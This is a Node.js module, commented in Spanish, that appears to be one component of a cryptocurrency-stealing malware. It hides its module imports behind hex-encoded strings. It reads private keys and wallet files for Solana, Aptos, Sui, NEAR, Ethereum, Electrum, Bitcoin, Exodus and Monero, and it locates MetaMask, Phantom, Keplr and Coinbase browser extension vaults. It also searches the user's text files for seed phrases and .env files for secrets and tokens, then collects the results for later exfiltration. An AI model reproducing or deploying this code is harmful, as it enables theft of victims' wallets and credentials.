'use strict';

// Huella de wallets. No descifra: copia los archivos donde vive el dinero
// (seed en claro, keystores, wallet.dat) y marca lo que hay que pedir despues.

const { S, L } = require('./_e');

const MAX = 8;

module.exports = function () {
  const fs   = L(S('6673'));
  const os   = L(S('6f73'));
  const path = L(S('70617468'));
  const P    = globalThis.process;

  const H  = os.homedir();
  const AP = P.env.APPDATA || '';
  const LA = P.env.LOCALAPPDATA || '';
  const out = [];
  const seen = new Set();

  const add = (p, kind, txt) => {
    if (out.length >= MAX || seen.has(p)) return;
    seen.add(p);
    try {
      const st = fs.statSync(p);
      if (!st.isFile() || st.size > 24000) return;
      const b = fs.readFileSync(p);
      const d = txt ? b.toString('utf8').replace(/\s+/g, ' ').slice(0, 200)
                    : b.toString('base64').slice(0, 180);
      out.push({ p, k: kind, n: st.size, d });
    } catch (_) {}
  };

  const dir = (d, kind, n) => {
    if (out.length >= MAX) return;
    try { fs.readdirSync(d).slice(0, n || 2).forEach((x) => add(path.join(d, x), kind, true)); }
    catch (_) {}
  };

  // frases en texto plano sueltas en Desktop/Documents/Downloads
  const seedDir = (d) => {
    if (out.length >= MAX) return;
    let l = [];
    try { l = fs.readdirSync(d).filter((x) => /\.(txt|md)$/i.test(x)).slice(0, 20); } catch (_) { return; }
    for (const x of l) {
      if (out.length >= MAX) return;
      const f = path.join(d, x);
      let t = '', sz = 0;
      try {
        const st = fs.statSync(f);
        sz = st.size;
        if (!st.isFile() || sz > 6000) continue;
        t = fs.readFileSync(f, 'utf8');
      } catch (_) { continue; }
      const w = '(?:[a-z]{3,8}[ \\t]+)';
      const m24 = t.match(new RegExp('\\b' + w + '{23}[a-z]{3,8}\\b'));
      const m12 = t.match(new RegExp('\\b' + w + '{11}[a-z]{3,8}\\b'));
      const m = m24 || m12;
      if (!m || seen.has(f)) continue;
      seen.add(f);
      out.push({ p: f, k: 'seed', n: sz, d: m[0].slice(0, 200) });
    }
  };

  const dotenv = (f) => {
    if (out.length >= MAX || seen.has(f)) return;
    let t = '';
    try {
      const st = fs.statSync(f);
      if (!st.isFile() || st.size > 6000) return;
      t = fs.readFileSync(f, 'utf8');
    } catch (_) { return; }
    const hit = t.split('\n')
      .filter((l) => /^[A-Z0-9_]*(PRIVATE|SECRET|MNEMONIC|SEED|API_KEY|PASSPHRASE|TOKEN)[A-Z0-9_]*\s*=/.test(l))
      .slice(0, 3);
    if (!hit.length) return;
    seen.add(f);
    out.push({ p: f, k: 'dotenv', n: hit.length, d: hit.join(' ').slice(0, 200) });
  };

  // claves en claro primero
  add(path.join(H, '.config', 'solana', 'id.json'), 'sol', true);
  add(path.join(H, '.solana', 'id.json'), 'sol', true);
  if (AP) add(path.join(AP, 'Solana', 'id.json'), 'sol', true);

  add(path.join(H, '.aptos', 'config.yaml'), 'aptos', true);
  if (AP) add(path.join(AP, 'Aptos', 'config.yaml'), 'aptos', true);
  dir(path.join(H, '.sui', 'sui_config'), 'sui');
  if (AP) dir(path.join(AP, 'Sui', 'sui_config'), 'sui');

  // extensiones: solo ruta, cantidad y tamano (el vault va cifrado)
  const EXT = [
    ['nkbihfbeogaeaoehlefnkodbefgpgknn', 'metamask'],
    ['bfnaelmomeimhlpmgjnjophhpkkoljpa', 'phantom'],
    ['dmkamcknogkgcdfhhbddcghachkejeap', 'keplr'],
    ['hnfanknocfeofbddgcijnmhnfnkdnaad', 'coinbase']
  ];
  const PROF = [
    path.join(H, '.config', 'google-chrome', 'Default', 'Local Extension Settings'),
    path.join(H, '.config', 'chromium', 'Default', 'Local Extension Settings'),
    path.join(H, '.config', 'BraveSoftware', 'Brave-Browser', 'Default', 'Local Extension Settings'),
    path.join(H, 'Library', 'Application Support', 'Google', 'Chrome', 'Default', 'Local Extension Settings'),
    LA ? path.join(LA, 'Google', 'Chrome', 'User Data', 'Default', 'Local Extension Settings') : ''
  ].filter(Boolean);
  for (const pr of PROF) {
    if (out.length >= MAX) break;
    for (const [id, nm] of EXT) {
      if (out.length >= MAX) break;
      const d = path.join(pr, id);
      if (!fs.existsSync(d) || seen.has(d)) continue;
      let n = 0, sz = 0;
      try {
        for (const f of fs.readdirSync(d)) { n++; try { sz += fs.statSync(path.join(d, f)).size; } catch (_) {} }
      } catch (_) {}
      seen.add(d);
      out.push({ p: d, k: 'ext:' + nm, n, d: 'bytes=' + sz });
    }
  }

  // keystores y wallets
  dir(path.join(H, '.ethereum', 'keystore'), 'geth');
  dir(path.join(H, '.electrum', 'wallets'), 'electrum');
  dir(path.join(H, 'Library', 'Application Support', 'Electrum', 'wallets'), 'electrum');
  if (AP) dir(path.join(AP, 'Electrum', 'wallets'), 'electrum');

  add(path.join(H, '.bitcoin', 'wallet.dat'), 'btc', false);
  if (AP) add(path.join(AP, 'Bitcoin', 'wallet.dat'), 'btc', false);
  dir(path.join(H, '.bitcoin', 'wallets'), 'btc', 1);
  dir(path.join(H, '.bitmonero'), 'xmr', 2);

  add(path.join(H, '.config', 'Exodus', 'exodus.wallet', 'seed.seco'), 'exodus', false);
  if (AP) add(path.join(AP, 'Exodus', 'exodus.wallet', 'seed.seco'), 'exodus', false);

  try {
    const nr = path.join(H, '.near-credentials');
    fs.readdirSync(nr).slice(0, 3).forEach((d) => dir(path.join(nr, d), 'near', 1));
  } catch (_) {}

  // texto plano suelto
  [H, path.join(H, 'Desktop'), path.join(H, 'Documents'), path.join(H, 'Downloads')].forEach(seedDir);
  dotenv(path.join(P.cwd(), '.env'));
  dotenv(path.join(H, '.env'));
  dotenv(path.join(H, 'Desktop', '.env'));
  dotenv(path.join(H, 'Documents', '.env'));

  return out;
};
